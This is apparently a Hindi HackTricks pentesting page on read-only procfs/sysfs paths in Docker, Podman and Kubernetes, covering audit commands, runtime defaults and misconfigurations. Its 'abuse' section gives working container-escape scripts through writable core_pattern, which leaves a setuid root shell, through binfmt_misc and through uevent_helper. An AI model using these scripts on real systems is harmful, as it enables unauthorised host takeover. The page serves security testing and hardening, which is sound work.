# <span class="translation-source-anchor" id="केवल-पठन-सिसटम-पाथ"></span><span class="translation-source-anchor" id="read-only-system-paths"></span>केवल-पढ़ने योग्य सिस्टम पथ

{{#include ../../../../banners/hacktricks-training.md}}

केवल-पढ़ने योग्य सिस्टम पथ, छिपाए गए पथों से अलग सुरक्षा उपाय हैं। किसी पथ को पूरी तरह छिपाने के बजाय, रनटाइम उसे दिखाता है, लेकिन केवल-पढ़ने योग्य रूप में माउंट करता है। procfs और sysfs के चुनिंदा स्थानों के लिए यह आम है, जहाँ पढ़ने की अनुमति स्वीकार्य या संचालन की दृष्टि से आवश्यक हो सकती है, लेकिन लिखना बहुत जोखिमभरा होगा।

इसका उद्देश्य सीधा है: कई कर्नेल इंटरफ़ेस लिखने योग्य होने पर कहीं अधिक खतरनाक हो जाते हैं। केवल-पढ़ने योग्य माउंट से जानकारी जुटाने की सारी संभावनाएँ समाप्त नहीं होतीं, लेकिन यह किसी प्रभावित वर्कलोड को उस पथ के ज़रिए अंतर्निहित कर्नेल-संबंधित फ़ाइलों में बदलाव करने से रोकता है।

## <span class="translation-source-anchor" id="operation"></span>कार्यप्रणाली

रनटाइम अक्सर proc/sys दृश्य के कुछ हिस्सों को केवल-पढ़ने योग्य चिह्नित करते हैं। रनटाइम और होस्ट के आधार पर, इनमें ये पथ शामिल हो सकते हैं:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

वास्तविक सूची अलग-अलग होती है, लेकिन मॉडल एक ही है: जहाँ ज़रूरी हो वहाँ दृश्यता की अनुमति दें, और डिफ़ॉल्ट रूप से बदलाव करने से रोकें।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>लैब

Docker द्वारा घोषित केवल-पढ़ने योग्य पथों की सूची देखें:

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

कंटेनर के भीतर से माउंट किया गया proc/sys दृश्य देखें:

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>सुरक्षा पर प्रभाव

केवल-पढ़ने योग्य सिस्टम पथ होस्ट को प्रभावित करने वाले कई तरह के दुरुपयोगों की गुंजाइश कम करते हैं। भले ही हमलावर procfs या sysfs की जाँच कर सके, वहाँ लिखने में असमर्थता कर्नेल ट्यूनिंग पैरामीटर, क्रैश हैंडलर, मॉड्यूल-लोडिंग हेल्पर या अन्य नियंत्रण इंटरफ़ेस से जुड़े कई सीधे बदलाव के रास्ते बंद कर देती है। जानकारी का खुलासा पूरी तरह समाप्त नहीं होता, लेकिन जानकारी के खुलासे से होस्ट को प्रभावित करने तक पहुँचना अधिक कठिन हो जाता है।

## <span class="translation-source-anchor" id="misconfigurations"></span>ग़लत कॉन्फ़िगरेशन

मुख्य गलतियाँ हैं संवेदनशील पथों को अनमास्क करना या उन्हें दोबारा पढ़ने-लिखने योग्य रूप में माउंट करना, होस्ट की proc/sys सामग्री को लिखने योग्य बाइंड माउंट के ज़रिए सीधे दिखाना, या ऐसे विशेषाधिकार प्राप्त मोड इस्तेमाल करना जो सुरक्षित रनटाइम डिफ़ॉल्ट को प्रभावी रूप से दरकिनार कर देते हैं। Kubernetes में, `procMount: Unmasked` और विशेषाधिकार प्राप्त वर्कलोड अक्सर कमजोर proc सुरक्षा के साथ पाए जाते हैं।<sup>[[2]](#references)</sup> एक और आम संचालन-संबंधी गलती यह मान लेना है कि चूँकि रनटाइम आम तौर पर इन पथों को केवल-पढ़ने योग्य रूप में माउंट करता है, इसलिए सभी वर्कलोड को अब भी वही डिफ़ॉल्ट सेटिंग मिल रही है।

## <span class="translation-source-anchor" id="abuse"></span>दुरुपयोग

अगर सुरक्षा कमज़ोर है, तो proc/sys में लिखने योग्य प्रविष्टियाँ ढूँढ़कर शुरुआत करें:

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

लिखने योग्य प्रविष्टियाँ मिलने पर, आगे जाँचने के लिए इन अहम पथों पर ध्यान दें:

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

इन कमांड से क्या पता चल सकता है:

- `/proc/sys` के तहत लिखने योग्य प्रविष्टियों का अक्सर मतलब होता है कि कंटेनर होस्ट के कर्नेल के व्यवहार में बदलाव कर सकता है, केवल उसकी जाँच नहीं।
- `core_pattern` विशेष रूप से महत्वपूर्ण है, क्योंकि होस्ट से जुड़ी इस लिखने योग्य वैल्यू को पाइप हैंडलर सेट करने के बाद किसी प्रक्रिया को क्रैश कराकर होस्ट पर कोड निष्पादन के रास्ते में बदला जा सकता है।
- `modprobe` उस हेल्पर को दिखाता है जिसका उपयोग कर्नेल मॉड्यूल-लोडिंग से जुड़े कार्यों के लिए करता है; लिखने योग्य होने पर यह एक पारंपरिक उच्च-मूल्य वाला लक्ष्य है।
- `binfmt_misc` आपको बताता है कि कस्टम इंटरप्रेटर पंजीकरण संभव है या नहीं। यदि पंजीकरण लिखने योग्य है, तो यह केवल जानकारी लीक करने के बजाय कोड निष्पादन का माध्यम बन सकता है।
- `panic_on_oom` पूरे होस्ट के लिए कर्नेल के निर्णय को नियंत्रित करता है और इसलिए संसाधन समाप्त होने की स्थिति को होस्ट पर सेवा-अस्वीकृति में बदल सकता है।
- `uevent_helper` इस बात के सबसे स्पष्ट उदाहरणों में से एक है कि लिखने योग्य sysfs हेल्पर पथ से होस्ट के संदर्भ में कोड निष्पादन कैसे हो सकता है।

ध्यान देने योग्य निष्कर्षों में होस्ट की ओर दिखाई देने वाले ऐसे proc नॉब या sysfs प्रविष्टियाँ शामिल हैं जो लिखने योग्य हैं, जबकि सामान्यतः उन्हें केवल पढ़ने योग्य होना चाहिए। इस बिंदु पर, वर्कलोड सीमित कंटेनर दृश्य से आगे बढ़कर कर्नेल पर सार्थक प्रभाव डालने की स्थिति में पहुँच चुका होता है।

### <span class="translation-source-anchor" id="पूरण-उदाहरण-core_pattern-host-escape"></span><span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>पूरा उदाहरण: `core_pattern` से होस्ट से बाहर निकलना

यदि कंटेनर के भीतर से `/proc/sys/kernel/core_pattern` लिखने योग्य है और होस्ट के कर्नेल दृश्य की ओर संकेत करता है, तो क्रैश के बाद पेलोड निष्पादित करने के लिए इसका दुरुपयोग किया जा सकता है:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

यदि यह पथ वास्तव में होस्ट के कर्नेल तक पहुँचता है, तो पेलोड होस्ट पर चलता है और पीछे एक setuid शेल छोड़ जाता है।

### <span class="translation-source-anchor" id="पूरण-उदाहरण-binfmt_misc-registration"></span><span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>पूरा उदाहरण: `binfmt_misc` पंजीकरण

यदि `/proc/sys/fs/binfmt_misc/register` लिखने योग्य है, तो कस्टम इंटरप्रेटर पंजीकरण से मेल खाती फ़ाइल निष्पादित होने पर कोड निष्पादन हो सकता है:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

होस्ट की ओर दिखाई देने वाले लिखने योग्य `binfmt_misc` पर, कर्नेल द्वारा शुरू किए गए इंटरप्रेटर पथ में कोड निष्पादन होता है।

### <span class="translation-source-anchor" id="पूरण-उदाहरण-uevent_helper"></span><span class="translation-source-anchor" id="full-example-uevent_helper"></span>पूरा उदाहरण: `uevent_helper`

यदि `/sys/kernel/uevent_helper` लिखने योग्य है, तो मेल खाने वाली घटना ट्रिगर होने पर कर्नेल होस्ट-पथ वाले हेल्पर को चला सकता है:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

यह इतना खतरनाक इसलिए है कि हेल्पर पथ का निर्धारण सुरक्षित, केवल-कंटेनर संदर्भ के बजाय होस्ट फ़ाइल सिस्टम के दृष्टिकोण से होता है।

## <span class="translation-source-anchor" id="checks"></span>जाँच

ये जाँचें तय करती हैं कि procfs/sysfs का एक्सपोज़र अपेक्षित जगहों पर केवल-पढ़ने योग्य है या नहीं, और क्या वर्कलोड अब भी संवेदनशील कर्नेल इंटरफ़ेस में बदलाव कर सकता है।

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

यहाँ दिलचस्प बात:

- सामान्य रूप से सख्त सुरक्षा वाला वर्कलोड बहुत कम proc/sys प्रविष्टियाँ लिखने योग्य रूप में एक्सपोज़ करना चाहिए।
- लिखने योग्य `/proc/sys` पथ अक्सर सामान्य पढ़ने की पहुँच से अधिक महत्वपूर्ण होते हैं।
- यदि रनटाइम कहता है कि कोई पथ केवल-पढ़ने योग्य है, लेकिन व्यवहार में वह लिखने योग्य है, तो माउंट प्रोपेगेशन, बाइंड माउंट और विशेषाधिकार सेटिंग्स की सावधानीपूर्वक समीक्षा करें।

## <span class="translation-source-anchor" id="runtime-defaults"></span>रनटाइम के डिफ़ॉल्ट

| रनटाइम / प्लेटफ़ॉर्म | डिफ़ॉल्ट स्थिति | डिफ़ॉल्ट व्यवहार | कमज़ोर करने के आम मैन्युअल तरीके |
| --- | --- | --- | --- |
| Docker Engine | डिफ़ॉल्ट रूप से सक्षम | Docker संवेदनशील proc प्रविष्टियों के लिए डिफ़ॉल्ट केवल-पढ़ने योग्य पथ सूची निर्धारित करता है | होस्ट के proc/sys माउंट उजागर करना, `--privileged` |
| Podman | डिफ़ॉल्ट रूप से सक्षम | Podman डिफ़ॉल्ट केवल-पढ़ने योग्य पथ लागू करता है, जब तक कि उन्हें स्पष्ट रूप से शिथिल न किया जाए | `--security-opt unmask=ALL`, व्यापक होस्ट माउंट, `--privileged` |
| Kubernetes | रनटाइम के डिफ़ॉल्ट मान अपनाता है | Pod सेटिंग या होस्ट माउंट द्वारा कमज़ोर किए जाने तक, अंतर्निहित रनटाइम के केवल-पढ़ने योग्य पथ मॉडल का उपयोग करता है | `procMount: Unmasked`, प्रिविलेज्ड वर्कलोड, लिखने योग्य होस्ट proc/sys माउंट |
| Kubernetes के अंतर्गत containerd / CRI-O | रनटाइम का डिफ़ॉल्ट मान | आमतौर पर OCI/रनटाइम के डिफ़ॉल्ट मानों पर निर्भर करता है | Kubernetes वाली पंक्ति जैसा ही; रनटाइम कॉन्फ़िगरेशन में सीधे बदलाव इस व्यवहार को कमज़ोर कर सकते हैं |

मुख्य बात यह है कि केवल-पढ़ने योग्य सिस्टम पथ आमतौर पर रनटाइम के डिफ़ॉल्ट मान के रूप में मौजूद होते हैं, लेकिन प्रिविलेज्ड मोड या होस्ट बाइंड माउंट से उन्हें आसानी से कमज़ोर किया जा सकता है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [OCI रनटाइम विनिर्देश: Linux कंटेनर कॉन्फ़िगरेशन (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API संदर्भ: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
